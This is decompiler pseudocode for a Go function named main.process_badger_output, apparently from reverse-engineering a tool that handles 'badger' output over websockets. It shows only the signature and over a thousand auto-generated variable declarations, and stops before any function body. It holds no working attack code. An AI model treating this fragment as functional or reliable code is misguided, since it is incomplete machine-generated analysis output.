// main.process_badger_output
_2__QWORDs __golang main.process_badger_output(
        __int64 a1,
        __int64 a2,
        __int64 ii,
        __int64 a4,
        const char *k,
        __int64 a6,
        __int64 a7,
        _BYTE *a8,
        int a9)
{
  __int64 v9; // r14
  __int64 v10; // rdx
  __int64 v11; // rax
  __int64 v12; // rax
  __int64 v13; // rcx
  _BYTE *v14; // r8
  __int64 v15; // rax
  __int64 v16; // rdx
  __int64 v17; // rdx
  __int64 v18; // rax
  __int64 v19; // rcx
  int v22; // ecx
  int v23; // edi
  int v24; // esi
  int v25; // r8d
  int v26; // r9d
  int v27; // r10d
  int v28; // r11d
  int v29; // ecx
  int v30; // edi
  int v31; // esi
  int v32; // r8d
  int v33; // r9d
  int v34; // r10d
  int v35; // r11d
  __int64 v36; // rcx
  int v37; // r11d
  __int64 v38; // rcx
  __int64 v39; // rdx
  __int64 v40; // rsi
  __int64 v41; // rdi
  __int64 v42; // r8
  __int64 v43; // r9
  __int64 v44; // r10
  int v45; // ecx
  int v46; // edi
  int v47; // esi
  int v48; // r8d
  int v49; // r9d
  int v50; // r10d
  int v51; // r11d
  int v52; // ecx
  int v53; // edi
  int v54; // esi
  int v55; // r8d
  int v56; // r9d
  int v57; // r10d
  int v58; // r11d
  int v59; // ecx
  int v60; // edi
  int v61; // esi
  int v62; // r8d
  int v63; // r9d
  int v64; // r10d
  int v65; // r11d
  int v66; // ecx
  int v67; // edi
  int v68; // esi
  int v69; // r8d
  int v70; // r9d
  int v71; // r10d
  int v72; // r11d
  int v73; // ecx
  int v74; // edi
  int v75; // esi
  int v76; // r8d
  int v77; // r9d
  int v78; // r10d
  int v79; // r11d
  int v80; // ecx
  int v81; // edi
  int v82; // esi
  int v83; // r8d
  int v84; // r9d
  int v85; // r10d
  int v86; // r11d
  int v87; // ecx
  int v88; // edi
  int v89; // esi
  int v90; // r8d
  int v91; // r9d
  int v92; // r10d
  int v93; // r11d
  int v94; // ecx
  int v95; // edi
  int v96; // esi
  int v97; // r8d
  int v98; // r9d
  int v99; // r10d
  int v100; // r11d
  int v101; // ecx
  int v102; // edi
  int v103; // esi
  int v104; // r8d
  int v105; // r9d
  int v106; // r10d
  int v107; // r11d
  __int64 v108; // rax
  __int64 v109; // rbx
  __int64 v110; // rax
  __int64 v111; // rax
  __int64 v112; // rcx
  __int64 v113; // rax
  __int64 v114; // rdx
  int v115; // ecx
  int v116; // edi
  int v117; // esi
  int v118; // r8d
  int v119; // r9d
  int v120; // r10d
  int v121; // r11d
  int v122; // ecx
  int v123; // edi
  int v124; // esi
  int v125; // r8d
  int v126; // r9d
  int v127; // r10d
  int v128; // r11d
  __int64 v129; // rax
  __int64 v130; // rax
  __int64 v131; // rax
  __int64 v132; // rax
  int v133; // ecx
  int v134; // edi
  int v135; // esi
  int v136; // r8d
  int v137; // r9d
  int v138; // r10d
  int v139; // r11d
  __int64 v140; // rax
  __int64 v141; // rax
  int v142; // ecx
  int v143; // edi
  int v144; // esi
  int v145; // r8d
  int v146; // r9d
  int v147; // r10d
  int v148; // r11d
  int v149; // ecx
  int v150; // edi
  int v151; // esi
  int v152; // r8d
  int v153; // r9d
  int v154; // r10d
  int v155; // r11d
  int v156; // ecx
  int v157; // edi
  int v158; // esi
  int v159; // r8d
  int v160; // r9d
  int v161; // r10d
  int v162; // r11d
  __int64 v163; // rcx
  __int64 v164; // rdx
  __int64 v165; // rax
  int v166; // ecx
  int v167; // edi
  int v168; // esi
  int v169; // r8d
  int v170; // r9d
  int v171; // r10d
  int v172; // r11d
  __int64 v173; // rcx
  __int64 v174; // rdx
  int v175; // ecx
  int v176; // edi
  int v177; // esi
  int v178; // r8d
  int v179; // r9d
  int v180; // r10d
  int v181; // r11d
  __int64 v182; // r9
  _BYTE *v183; // r8
  int v184; // ecx
  int v185; // edi
  int v186; // esi
  int v187; // r8d
  int v188; // r9d
  int v189; // r10d
  int v190; // r11d
  _BYTE *v191; // rax
  int v192; // ecx
  int v193; // edi
  int v194; // esi
  int v195; // r8d
  int v196; // r9d
  int v197; // r10d
  int v198; // r11d
  __int64 v199; // rax
  __int64 v200; // rbx
  uint8 *v201; // rcx
  int v202; // edi
  int v203; // esi
  int v204; // r8d
  int v205; // r9d
  int v206; // r10d
  int v207; // r11d
  __int64 v208; // rcx
  __int64 v209; // rax
  __int64 v210; // rbx
  int v211; // eax
  int v212; // ecx
  int v213; // ebx
  int v214; // edi
  int v215; // esi
  int v216; // r8d
  int v217; // r9d
  int v218; // r10d
  int v219; // r11d
  __int64 v220; // rax
  __int64 v221; // rbx
  int v222; // ecx
  int v223; // edi
  int v224; // esi
  int v225; // r8d
  int v226; // r9d
  int v227; // r10d
  int v228; // r11d
  __int128 v229; // rdi
  __int64 v230; // rax
  __int64 v231; // rbx
  __int64 v232; // rcx
  __int64 v233; // rax
  __int64 v234; // rbx
  uint8 *v235; // rcx
  void **v236; // r11
  int v237; // edi
  int v238; // esi
  int v239; // r8d
  int v240; // r9d
  int v241; // r10d
  int v242; // r11d
  __int64 v243; // rax
  __int64 v244; // rax
  void **v245; // r11
  int v246; // eax
  int v247; // ebx
  int v248; // edi
  int v249; // esi
  int v250; // r8d
  int v251; // r9d
  int v252; // r10d
  int v253; // r11d
  _WORD *v254; // rdx
  int v255; // ecx
  int v256; // edi
  int v257; // esi
  int v258; // r8d
  int v259; // r9d
  int v260; // r10d
  int v261; // r11d
  __int64 v262; // rcx
  unsigned __int64 v263; // rdx
  __int64 v264; // rsi
  __int64 v265; // rdi
  __int64 v266; // rbx
  __int64 v267; // rdx
  __int64 v268; // rbx
  const char *v269; // rax
  __int64 v270; // rcx
  __int64 v271; // rdx
  const char *v272; // rdx
  __int64 v273; // rdx
  __int64 v274; // rcx
  int v275; // ecx
  int v276; // edi
  int v277; // esi
  int v278; // r8d
  int v279; // r9d
  int v280; // r10d
  int v281; // r11d
  __int64 v282; // rax
  __int64 v283; // rax
  __int64 v284; // rax
  _QWORD *v285; // rdx
  _BYTE *v286; // r9
  __int64 v287; // rax
  __int64 v288; // rax
  __int64 v289; // rax
  __int64 v290; // rax
  __int64 v291; // rax
  __int64 v292; // rax
  __int64 v293; // rax
  __int64 v294; // rax
  __int64 v295; // rax
  __int64 v296; // rax
  __int64 v297; // rax
  __int64 v298; // rcx
  __int64 v299; // rdx
  __int64 v300; // rax
  __int64 v301; // rax
  __int64 v302; // rax
  int v303; // ecx
  int v304; // edi
  int v305; // esi
  int v306; // r8d
  int v307; // r9d
  int v308; // r10d
  int v309; // r11d
  __int64 v310; // rax
  __int64 v311; // rax
  int v312; // ecx
  int v313; // edi
  int v314; // esi
  int v315; // r8d
  int v316; // r9d
  int v317; // r10d
  int v318; // r11d
  int v319; // ecx
  int v320; // edi
  int v321; // esi
  int v322; // r8d
  int v323; // r9d
  int v324; // r10d
  int v325; // r11d
  int v326; // ecx
  int v327; // edi
  int v328; // esi
  int v329; // r8d
  int v330; // r9d
  int v331; // r10d
  int v332; // r11d
  __int64 v333; // rcx
  signed __int64 v334; // rdx
  __int64 v335; // rcx
  signed __int64 v336; // rdx
  __int64 v337; // rsi
  __int64 v338; // rbx
  __int64 v339; // rcx
  signed __int64 v340; // rdx
  __int64 v341; // rax
  __int64 v342; // rax
  __int64 v343; // rax
  __int64 v344; // rax
  __int64 v345; // rax
  __int64 v346; // rax
  __int64 v347; // rax
  __int64 v348; // rax
  __int64 v349; // rax
  __int64 v350; // rax
  __int64 v351; // rax
  __int64 v352; // rax
  __int64 v353; // rax
  void **v354; // rax
  uint8 *v355; // rdx
  void **v356; // r11
  __int64 v357; // rax
  __int64 v358; // rax
  __int64 v359; // rax
  uint8 *v360; // rcx
  void **v361; // r11
  __int64 v362; // rax
  uint8 *v363; // rcx
  void **v364; // r11
  __int64 v365; // rax
  __int64 v366; // rax
  __int64 v367; // rax
  uint8 *v368; // rcx
  void **v369; // r11
  __int64 v370; // rax
  uint8 *v371; // rcx
  void **v372; // r11
  __int64 v373; // rax
  __int64 v374; // rax
  uint8 *v375; // rcx
  void **v376; // r11
  __int64 v377; // rax
  __int64 v378; // rax
  __int64 v379; // rax
  uint8 *v380; // rcx
  void **v381; // r11
  __int64 v382; // rax
  __int64 v383; // rsi
  __int64 v384; // rax
  __int64 v385; // rax
  __int64 v386; // rax
  __int64 v387; // rax
  uint8 *v388; // rcx
  void **v389; // r11
  __int64 v390; // rax
  __int64 v391; // rax
  __int64 v392; // rax
  uint8 *v393; // rcx
  void **v394; // r11
  __int64 v395; // rax
  __int64 v396; // rax
  __int64 v397; // rax
  __int64 v398; // rax
  __int64 v399; // rax
  unsigned __int64 v400; // rcx
  __int64 v401; // rbx
  __int64 v402; // rdx
  __int64 v403; // rbx
  __int64 v404; // rax
  __int64 v405; // rax
  __int64 v406; // rax
  __int64 v407; // rax
  int v408; // ecx
  int v409; // edi
  int v410; // esi
  int v411; // r8d
  int v412; // r9d
  int v413; // r10d
  int v414; // r11d
  __int64 v415; // rax
  int v416; // ecx
  int v417; // edi
  int v418; // esi
  int v419; // r8d
  int v420; // r9d
  int v421; // r10d
  int v422; // r11d
  __int64 v423; // rax
  int v424; // ecx
  int v425; // edi
  int v426; // esi
  int v427; // r8d
  int v428; // r9d
  int v429; // r10d
  int v430; // r11d
  __int64 v431; // rax
  __int64 v432; // rax
  __int64 v433; // rax
  __int64 v434; // rcx
  __int64 v435; // rdx
  __int64 v436; // rsi
  __int64 v437; // rdi
  char v438; // r8
  __int64 v439; // r9
  int v440; // ecx
  int v441; // edi
  int v442; // esi
  int v443; // r8d
  int v444; // r9d
  int v445; // r10d
  int v446; // r11d
  int v447; // ecx
  int v448; // edi
  int v449; // esi
  int v450; // r8d
  int v451; // r9d
  int v452; // r10d
  int v453; // r11d
  int v454; // ecx
  int v455; // edi
  int v456; // esi
  int v457; // r8d
  int v458; // r9d
  int v459; // r10d
  int v460; // r11d
  __int64 v461; // rcx
  __int64 v462; // rdx
  __int64 v463; // r10
  __int64 v464; // rcx
  __int64 v465; // rcx
  _WORD *v466; // r12
  __int16 v467; // r13
  __int64 v468; // rdx
  __int64 v469; // rdx
  __int64 v470; // rdx
  __int64 v471; // r8
  __int64 v472; // rcx
  __int64 v473; // rax
  __int64 v474; // rax
  __int64 v475; // rdx
  int v476; // ecx
  int v477; // edi
  int v478; // esi
  int v479; // r8d
  int v480; // r9d
  int v481; // r10d
  int v482; // r11d
  int v483; // ecx
  int v484; // edi
  int v485; // esi
  int v486; // r8d
  int v487; // r9d
  int v488; // r10d
  int v489; // r11d
  int v490; // ecx
  int v491; // edi
  int v492; // esi
  int v493; // r8d
  int v494; // r9d
  int v495; // r10d
  int v496; // r11d
  __int64 *v497; // rax
  unsigned __int64 v498; // rbx
  __int64 v499; // rdx
  __int64 v500; // rax
  __int64 *v501; // rdx
  __int64 v502; // rcx
  void **v503; // r11
  __int64 v504; // rcx
  __int64 v505; // rcx
  uint8 *v506; // rbx
  void **v507; // r11
  int v508; // ecx
  int v509; // edi
  int v510; // esi
  int v511; // r8d
  int v512; // r9d
  int v513; // r10d
  int v514; // r11d
  bool v515; // zf
  __int64 v516; // rax
  __int64 v517; // rax
  int v518; // ecx
  int v519; // edi
  int v520; // esi
  int v521; // r8d
  int v522; // r9d
  int v523; // r10d
  int v524; // r11d
  __int64 v525; // rdx
  bool v526; // zf
  __int64 v527; // rax
  int v528; // ecx
  int v529; // edi
  int v530; // esi
  int v531; // r8d
  int v532; // r9d
  int v533; // r10d
  int v534; // r11d
  bool v535; // zf
  __int64 v536; // rax
  int v537; // ecx
  int v538; // edi
  int v539; // esi
  int v540; // r8d
  int v541; // r9d
  int v542; // r10d
  int v543; // r11d
  void **v544; // rax
  char *v545; // rdx
  char *v546; // rsi
  unsigned __int64 v547; // r8
  __int64 v548; // r9
  __int64 i; // rax
  __int64 v550; // rcx
  __int64 v551; // rdx
  __int64 v552; // rcx
  int v553; // ecx
  int v554; // edi
  int v555; // esi
  int v556; // r8d
  int v557; // r9d
  int v558; // r10d
  int v559; // r11d
  int v560; // ecx
  int v561; // edi
  int v562; // esi
  int v563; // r8d
  int v564; // r9d
  int v565; // r10d
  int v566; // r11d
  int v567; // edi
  int v568; // esi
  __int64 v569; // kr42F8_8
  __int64 v570; // rdx
  __int64 v571; // rax
  __int64 v572; // rax
  __int64 v573; // rax
  bool v574; // zf
  __int64 v575; // rax
  bool v576; // zf
  __int64 v577; // rax
  __int64 v578; // rax
  __int64 v579; // rax
  __int64 v580; // rax
  __int64 v581; // rax
  __int64 v582; // rax
  __int64 v583; // rax
  __int64 v584; // rax
  __int64 v585; // rax
  int v586; // ecx
  int v587; // edi
  int v588; // esi
  int v589; // r8d
  int v590; // r9d
  int v591; // r10d
  int v592; // r11d
  int v593; // ecx
  int v594; // edi
  int v595; // esi
  int v596; // r8d
  int v597; // r9d
  int v598; // r10d
  int v599; // r11d
  int v600; // ecx
  int v601; // kr00_4
  int v602; // ecx
  int v603; // edi
  int v604; // esi
  int v605; // r8d
  int v606; // r9d
  int v607; // r10d
  int v608; // r11d
  int v609; // ecx
  int v610; // edi
  int v611; // esi
  int v612; // r8d
  int v613; // r9d
  int v614; // r10d
  int v615; // r11d
  int v616; // ecx
  int v617; // edi
  int v618; // esi
  int v619; // r8d
  int v620; // r9d
  int v621; // r10d
  int v622; // r11d
  int v623; // ecx
  int v624; // edi
  int v625; // esi
  int v626; // r8d
  int v627; // r9d
  int v628; // r10d
  int v629; // r11d
  int v630; // ecx
  int v631; // edi
  int v632; // esi
  int v633; // r8d
  int v634; // r9d
  int v635; // r10d
  int v636; // r11d
  int v637; // ecx
  int v638; // edi
  int v639; // esi
  int v640; // r8d
  int v641; // r9d
  int v642; // r10d
  int v643; // r11d
  int v644; // ecx
  int v645; // edi
  int v646; // esi
  int v647; // r8d
  int v648; // r9d
  int v649; // r10d
  int v650; // r11d
  int v651; // ecx
  int v652; // edi
  int v653; // esi
  int v654; // r8d
  int v655; // r9d
  int v656; // r10d
  int v657; // r11d
  int v658; // ecx
  int v659; // edi
  int v660; // esi
  int v661; // r8d
  int v662; // r9d
  int v663; // r10d
  int v664; // r11d
  int v665; // ecx
  int v666; // edi
  int v667; // esi
  int v668; // r8d
  int v669; // r9d
  int v670; // r10d
  int v671; // r11d
  int v672; // ecx
  int v673; // edi
  int v674; // esi
  int v675; // r8d
  int v676; // r9d
  int v677; // r10d
  int v678; // r11d
  int v679; // ecx
  int v680; // edi
  int v681; // esi
  int v682; // r8d
  int v683; // r9d
  int v684; // r10d
  int v685; // r11d
  int v686; // ecx
  int v687; // edi
  int v688; // esi
  int v689; // r8d
  int v690; // r9d
  int v691; // r10d
  int v692; // r11d
  int v693; // ecx
  int v694; // edi
  int v695; // esi
  int v696; // r8d
  int v697; // r9d
  int v698; // r10d
  int v699; // r11d
  int v700; // ecx
  int v701; // edi
  int v702; // esi
  int v703; // r8d
  int v704; // r9d
  int v705; // r10d
  int v706; // r11d
  int v707; // eax
  int v708; // ecx
  int v709; // ebx
  int v710; // edi
  int v711; // esi
  int v712; // r8d
  int v713; // r9d
  int v714; // r10d
  int v715; // r11d
  int v716; // eax
  int v717; // ecx
  int v718; // ebx
  int v719; // edi
  int v720; // esi
  int v721; // r8d
  int v722; // r9d
  int v723; // r10d
  int v724; // r11d
  int v725; // eax
  int v726; // ecx
  int v727; // ebx
  int v728; // edi
  int v729; // esi
  int v730; // r8d
  int v731; // r9d
  int v732; // r10d
  int v733; // r11d
  int v734; // ecx
  int v735; // edi
  int v736; // esi
  int v737; // r8d
  int v738; // r9d
  int v739; // r10d
  int v740; // r11d
  __int64 v741; // rcx
  char *v742; // rdx
  _BYTE *v743; // r8
  __int64 v744; // rbx
  char *v745; // rsi
  __int64 v746; // rdx
  int v747; // ecx
  int v748; // edi
  int v749; // esi
  int v750; // r8d
  int v751; // r9d
  int v752; // r10d
  int v753; // r11d
  int v754; // ecx
  int v755; // edi
  int v756; // esi
  int v757; // r8d
  int v758; // r9d
  int v759; // r10d
  int v760; // r11d
  __int64 v761; // rax
  __int64 v762; // rax
  __int64 v763; // rax
  __int64 v764; // rax
  int v765; // ecx
  int v766; // edi
  int v767; // esi
  int v768; // r8d
  int v769; // r9d
  int v770; // r10d
  int v771; // r11d
  __int64 v772; // rcx
  __int64 v773; // rax
  __int64 v774; // rax
  int v775; // ecx
  int v776; // edi
  int v777; // esi
  int v778; // r8d
  int v779; // r9d
  int v780; // r10d
  int v781; // r11d
  __int64 v782; // rax
  __int64 v783; // rax
  __int64 v784; // rax
  __int64 v785; // rax
  __int64 v786; // rax
  __int64 v787; // rax
  __int64 v788; // rax
  __int64 v789; // rax
  __int64 v790; // rax
  __int64 v791; // rax
  __int64 v792; // rcx
  __int64 v793; // rax
  int v794; // ecx
  int v795; // edi
  int v796; // esi
  int v797; // r8d
  int v798; // r9d
  int v799; // r10d
  int v800; // r11d
  __int64 v801; // rax
  int v802; // ecx
  int v803; // edi
  int v804; // esi
  int v805; // r8d
  int v806; // r9d
  int v807; // r10d
  int v808; // r11d
  int v809; // ecx
  int v810; // edi
  int v811; // esi
  int v812; // r8d
  int v813; // r9d
  int v814; // r10d
  int v815; // r11d
  int v816; // ecx
  int v817; // kr08_4
  int v818; // ecx
  int v819; // edi
  int v820; // esi
  int v821; // r8d
  int v822; // r9d
  int v823; // r10d
  int v824; // r11d
  int v825; // ecx
  int v826; // edi
  int v827; // esi
  int v828; // r8d
  int v829; // r9d
  int v830; // r10d
  int v831; // r11d
  int v832; // ecx
  int v833; // edi
  int v834; // esi
  int v835; // r8d
  int v836; // r9d
  int v837; // r10d
  int v838; // r11d
  __int64 v839; // rax
  __int64 v840; // rax
  __int64 v841; // rax
  __int64 v842; // rax
  int v843; // ecx
  int v844; // edi
  int v845; // esi
  int v846; // r8d
  int v847; // r9d
  int v848; // r10d
  int v849; // r11d
  int v850; // ecx
  int v851; // edi
  int v852; // esi
  int v853; // r8d
  int v854; // r9d
  int v855; // r10d
  int v856; // r11d
  int v857; // eax
  int v858; // ecx
  int v859; // ebx
  int v860; // edi
  int v861; // esi
  int v862; // r8d
  int v863; // r9d
  int v864; // r10d
  int v865; // r11d
  int v866; // eax
  int v867; // ecx
  int v868; // ebx
  int v869; // edi
  int v870; // esi
  int v871; // r8d
  int v872; // r9d
  int v873; // r10d
  int v874; // r11d
  int v875; // eax
  int v876; // ecx
  int v877; // ebx
  int v878; // edi
  int v879; // esi
  int v880; // r8d
  int v881; // r9d
  int v882; // r10d
  int v883; // r11d
  int v884; // ecx
  int v885; // edi
  int v886; // esi
  int v887; // r8d
  int v888; // r9d
  int v889; // r10d
  int v890; // r11d
  int v891; // ecx
  int v892; // edi
  int v893; // esi
  int v894; // r8d
  int v895; // r9d
  int v896; // r10d
  int v897; // r11d
  int v898; // ecx
  int v899; // edi
  int v900; // esi
  int v901; // r8d
  int v902; // r9d
  int v903; // r10d
  int v904; // r11d
  _BYTE *v905; // r8
  __int64 v906; // rax
  __int64 v907; // rax
  __int64 v908; // rax
  int v909; // ecx
  int v910; // edi
  int v911; // esi
  int v912; // r8d
  int v913; // r9d
  int v914; // r10d
  int v915; // r11d
  __int64 v916; // rax
  __int64 v917; // rax
  __int64 v918; // rax
  __int64 v919; // rax
  __int64 v920; // rax
  __int64 v921; // rax
  __int64 v922; // rax
  __int64 v923; // rax
  __int64 v924; // rax
  __int64 v925; // rax
  __int64 v926; // rax
  __int64 v927; // rax
  __int64 v928; // rax
  __int64 v929; // rdx
  __int64 v930; // r10
  __int64 v931; // rcx
  __int64 v932; // rsi
  __int64 v933; // rdi
  int v934; // ecx
  int v935; // edi
  int v936; // esi
  int v937; // r8d
  int v938; // r9d
  int v939; // r10d
  int v940; // r11d
  __int64 v941; // rsi
  __int64 v942; // rsi
  __int64 v943; // kr4058_8
  __int64 v944; // rcx
  __int64 v945; // rax
  __int64 v946; // rax
  int v947; // ecx
  int v948; // edi
  int v949; // esi
  int v950; // r8d
  int v951; // r9d
  int v952; // r10d
  int v953; // r11d
  char v954; // al
  __int64 v955; // rcx
  __int64 v956; // rbx
  __int64 v957; // r8
  __int64 v958; // r9
  uint8 **v959; // rax
  uint8 *v960; // rdx
  void **v961; // r11
  uint8 *v962; // rdx
  void **v963; // r11
  uint8 *v964; // rbx
  void **v965; // r11
  __int64 v966; // rax
  __int64 v967; // rax
  int v968; // ecx
  int v969; // edi
  int v970; // esi
  int v971; // r8d
  int v972; // r9d
  int v973; // r10d
  int v974; // r11d
  _QWORD *v975; // rax
  __int64 v976; // rax
  __int64 v977; // rax
  __int64 v978; // rax
  __int64 v979; // rax
  int v980; // ecx
  int v981; // edi
  int v982; // esi
  int v983; // r8d
  int v984; // r9d
  int v985; // r10d
  int v986; // r11d
  __int64 v987; // rax
  _QWORD *v988; // rax
  __int64 v989; // rdx
  void **v990; // r11
  _QWORD *v991; // rax
  __int64 v992; // r10
  void **v993; // r11
  _QWORD *v994; // rax
  __int64 v995; // rcx
  void **v996; // r11
  __int64 v997; // rax
  __int64 v998; // rax
  __int64 v999; // rax
  __int64 v1000; // rax
  __int64 v1001; // rax
  __int64 v1002; // rax
  __int64 v1003; // rax
  __int64 v1004; // rax
  int v1005; // ecx
  int v1006; // edi
  int v1007; // esi
  int v1008; // r8d
  int v1009; // r9d
  int v1010; // r10d
  int v1011; // r11d
  int v1012; // ecx
  int v1013; // edi
  int v1014; // esi
  int v1015; // r8d
  int v1016; // r9d
  int v1017; // r10d
  int v1018; // r11d
  int v1019; // ecx
  int v1020; // edi
  int v1021; // esi
  int v1022; // r8d
  int v1023; // r9d
  int v1024; // r10d
  int v1025; // r11d
  int v1026; // edi
  __int64 v1027; // rsi
  int v1028; // r8d
  int v1029; // r9d
  int v1030; // r10d
  int v1031; // r11d
  __int64 v1032; // rcx
  __int64 v1033; // rdx
  __int64 v1034; // rcx
  __int64 v1035; // rdx
  int v1036; // ecx
  int v1037; // edi
  int v1038; // esi
  int v1039; // r8d
  int v1040; // r9d
  int v1041; // r10d
  int v1042; // r11d
  __int64 v1043; // rcx
  __int64 v1044; // rdx
  __int64 v1045; // rax
  __int64 v1046; // rax
  int v1047; // ecx
  int v1048; // edi
  int v1049; // esi
  int v1050; // r8d
  int v1051; // r9d
  int v1052; // r10d
  int v1053; // r11d
  int v1054; // ecx
  int v1055; // edi
  int v1056; // esi
  int v1057; // r8d
  int v1058; // r9d
  int v1059; // r10d
  int v1060; // r11d
  __int64 v1061; // rdx
  __int64 v1062; // rbx
  const char *v1063; // rax
  __int64 v1064; // rcx
  __int64 v1065; // rdx
  const char *v1066; // rsi
  int v1067; // ecx
  int v1068; // edi
  int v1069; // esi
  int v1070; // r8d
  int v1071; // r9d
  int v1072; // r10d
  int v1073; // r11d
  int v1074; // ecx
  int v1075; // edi
  int v1076; // esi
  int v1077; // r8d
  int v1078; // r9d
  int v1079; // r10d
  int v1080; // r11d
  int v1081; // ecx
  int v1082; // edi
  int v1083; // esi
  int v1084; // r8d
  int v1085; // r9d
  int v1086; // r10d
  int v1087; // r11d
  __int64 v1088; // rcx
  _BYTE *v1089; // r8
  __int64 v1090; // rbx
  const char *v1091; // rax
  __int64 v1092; // rax
  __int64 v1093; // rax
  __int64 v1094; // rax
  __int64 v1095; // rax
  __int64 v1096; // rax
  __int64 v1097; // rax
  _BYTE *v1098; // r8
  __int64 v1099; // rax
  __int64 v1100; // rax
  __int64 v1101; // rax
  __int64 v1102; // rdx
  __int64 v1103; // rax
  __int64 v1104; // rax
  __int64 v1105; // rdx
  __int64 v1106; // rbx
  __int64 v1107; // rcx
  __int64 v1108; // rax
  __int64 v1109; // rax
  __int64 v1110; // rcx
  __int64 v1111; // rax
  __int64 v1112; // rax
  __int64 v1113; // rax
  __int64 v1114; // rax
  __int64 v1115; // r12
  __int64 v1116; // rcx
  __int64 v1117; // rcx
  __int64 v1118; // rbx
  const char *v1119; // rax
  __int64 v1120; // rax
  __int64 v1121; // rax
  __int64 v1122; // rcx
  __int64 v1123; // rdx
  __int64 v1124; // rsi
  __int64 v1125; // rbx
  __int64 v1126; // rax
  __int64 v1127; // r8
  __int64 v1128; // rbx
  __int64 v1129; // r8
  __int64 v1130; // rbx
  __int64 v1131; // rdx
  __int64 v1132; // rax
  __int64 v1133; // rax
  __int64 v1134; // rax
  __int64 v1135; // rax
  __int64 v1136; // rax
  __int64 v1137; // rax
  __int64 v1138; // rax
  __int64 v1139; // rax
  __int64 v1140; // rax
  __int64 v1141; // rax
  __int64 v1142; // rax
  __int64 v1143; // rax
  __int64 v1144; // rax
  __int64 v1145; // rax
  __int64 v1146; // rax
  __int64 v1147; // rax
  __int64 v1148; // rax
  __int64 v1149; // rax
  __int64 v1150; // rax
  __int64 v1151; // rax
  __int64 v1152; // rax
  __int64 v1153; // rax
  __int64 v1154; // rax
  __int64 v1155; // rax
  __int64 v1156; // rax
  __int64 v1157; // rax
  __int64 v1158; // rax
  __int64 v1159; // rax
  __int64 v1160; // rax
  __int64 v1161; // rax
  __int64 v1162; // rax
  __int64 v1163; // rax
  __int64 v1164; // rax
  __int64 v1165; // rax
  __int64 v1166; // rax
  __int64 v1167; // rax
  __int64 v1168; // rax
  __int64 v1169; // rax
  __int64 v1170; // rax
  __int64 v1171; // rax
  __int64 v1172; // rax
  __int64 v1173; // rax
  __int64 v1174; // rax
  __int64 v1175; // rax
  __int64 v1176; // rax
  __int64 v1177; // rax
  __int64 v1178; // rax
  __int64 v1179; // rax
  __int64 v1180; // rax
  __int64 v1181; // rax
  __int64 v1182; // rax
  __int64 v1183; // rax
  __int64 v1184; // rax
  __int64 v1185; // rax
  __int64 v1186; // rax
  __int64 v1187; // rax
  __int64 v1188; // rax
  __int64 v1189; // rax
  __int64 v1190; // rax
  __int64 v1191; // rax
  __int64 v1192; // rax
  __int64 v1193; // rax
  __int64 v1194; // rax
  __int64 v1195; // rax
  __int64 v1196; // rax
  __int64 v1197; // rax
  __int64 v1198; // rax
  __int64 v1199; // rax
  __int64 v1200; // rax
  __int64 v1201; // rax
  __int64 v1202; // rax
  __int64 v1203; // rax
  __int64 v1204; // rax
  __int64 v1205; // rax
  __int64 v1206; // rax
  __int64 v1207; // rax
  __int64 v1208; // rax
  __int64 v1209; // rax
  __int64 v1210; // rax
  __int64 v1211; // rax
  __int64 v1212; // rax
  __int64 v1213; // rax
  __int64 v1214; // rax
  __int64 v1215; // rax
  __int64 v1216; // rax
  __int64 v1217; // rax
  __int64 v1218; // rax
  __int64 v1219; // rax
  int v1220; // ecx
  int v1221; // edi
  int v1222; // esi
  int v1223; // r8d
  int v1224; // r9d
  int v1225; // r10d
  int v1226; // r11d
  __int64 v1227; // rbx
  __int64 v1228; // rax
  __int64 v1229; // rax
  __int64 v1230; // rax
  __int64 v1231; // rax
  __int64 v1232; // rax
  __int64 v1233; // rax
  __int64 v1234; // rax
  __int64 v1235; // rcx
  __int64 v1236; // rcx
  _QWORD *v1237; // rax
  __int64 v1238; // rax
  __int64 v1239; // rbx
  uint8 *v1240; // rcx
  void **v1241; // r11
  `*github.com/gorilla/websocket.Conn` *v1242; // rax
  int v1243; // edi
  int v1244; // esi
  int v1245; // r8d
  int v1246; // r9d
  int v1247; // r10d
  int v1248; // r11d
  __int64 v1249; // r11
  __int64 v1250; // rcx
  __int64 v1251; // r9
  __int64 v1252; // r8
  __int64 v1253; // rax
  __int64 v1254; // rbx
  const char *v1255; // rax
  _WORD *v1256; // r12
  __int64 v1257; // r12
  __int64 v1258; // rcx
  __int64 v1259; // r12
  __int64 v1260; // rcx
  __int64 v1261; // rbx
  const char *v1262; // rax
  __int64 v1263; // r8
  __int64 v1264; // rbx
  __int64 v1265; // rcx
  __int64 v1266; // rax
  __int64 v1267; // rax
  __int64 v1268; // rbx
  const char *v1269; // rax
  __int64 v1270; // rsi
  __int64 v1271; // r8
  __int64 v1272; // rcx
  __int64 v1273; // r8
  __int64 v1274; // rbx
  __int64 v1275; // rbx
  uint8 *v1276; // rdx
  __int64 v1277; // rsi
  const char *v1278; // rcx
  unsigned __int64 v1279; // r10
  unsigned __int8 *v1280; // r9
  __int64 v1281; // r11
  __int64 v1282; // r8
  __int64 v1283; // r12
  __int64 v1284; // rdx
  __int64 v1285; // rbx
  uint8 *v1286; // rax
  __int64 v1287; // rcx
  __int64 v1288; // rcx
  void **v1289; // rdx
  void **v1290; // r11
  __int64 v1291; // rdx
  void **v1292; // r10
  void **v1293; // r11
  __int64 v1294; // rbx
  const char *v1295; // rax
  _WORD *v1296; // rdx
  __int64 v1297; // rbx
  const char *v1298; // rax
  __int64 v1299; // rsi
  __int64 v1300; // r8
  __int64 v1301; // r9
  const char *v1302; // rbx
  __int64 v1303; // rax
  __int64 v1304; // rax
  __int64 v1305; // rax
  __int64 v1306; // rax
  __int64 v1307; // rax
  __int64 v1308; // rcx
  __int64 v1309; // rbx
  void *v1310; // rcx
  __int64 v1311; // rdx
  void **v1312; // r11
  __int64 v1313; // rax
  __int64 v1314; // rax
  __int64 v1315; // rax
  __int64 v1316; // rax
  int v1317; // ecx
  int v1318; // edi
  int v1319; // esi
  int v1320; // r8d
  int v1321; // r9d
  int v1322; // r10d
  int v1323; // r11d
  __int64 v1324; // rax
  int v1325; // ecx
  int v1326; // edi
  int v1327; // esi
  int v1328; // r8d
  int v1329; // r9d
  int v1330; // r10d
  int v1331; // r11d
  __int64 v1332; // r10
  __int64 v1333; // rax
  __int64 v1334; // rcx
  __int64 v1335; // rax
  int v1336; // r11d
  char *v1337; // rbx
  char *v1338; // rdx
  __int64 v1339; // rdi
  unsigned __int64 v1340; // rcx
  __int64 v1341; // r9
  __int64 v1342; // rax
  __int64 v1343; // r8
  __int64 v1344; // rsi
  char *v1345; // rbx
  void **v1346; // rax
  char *v1347; // rcx
  void **v1348; // r11
  __int64 v1349; // rcx
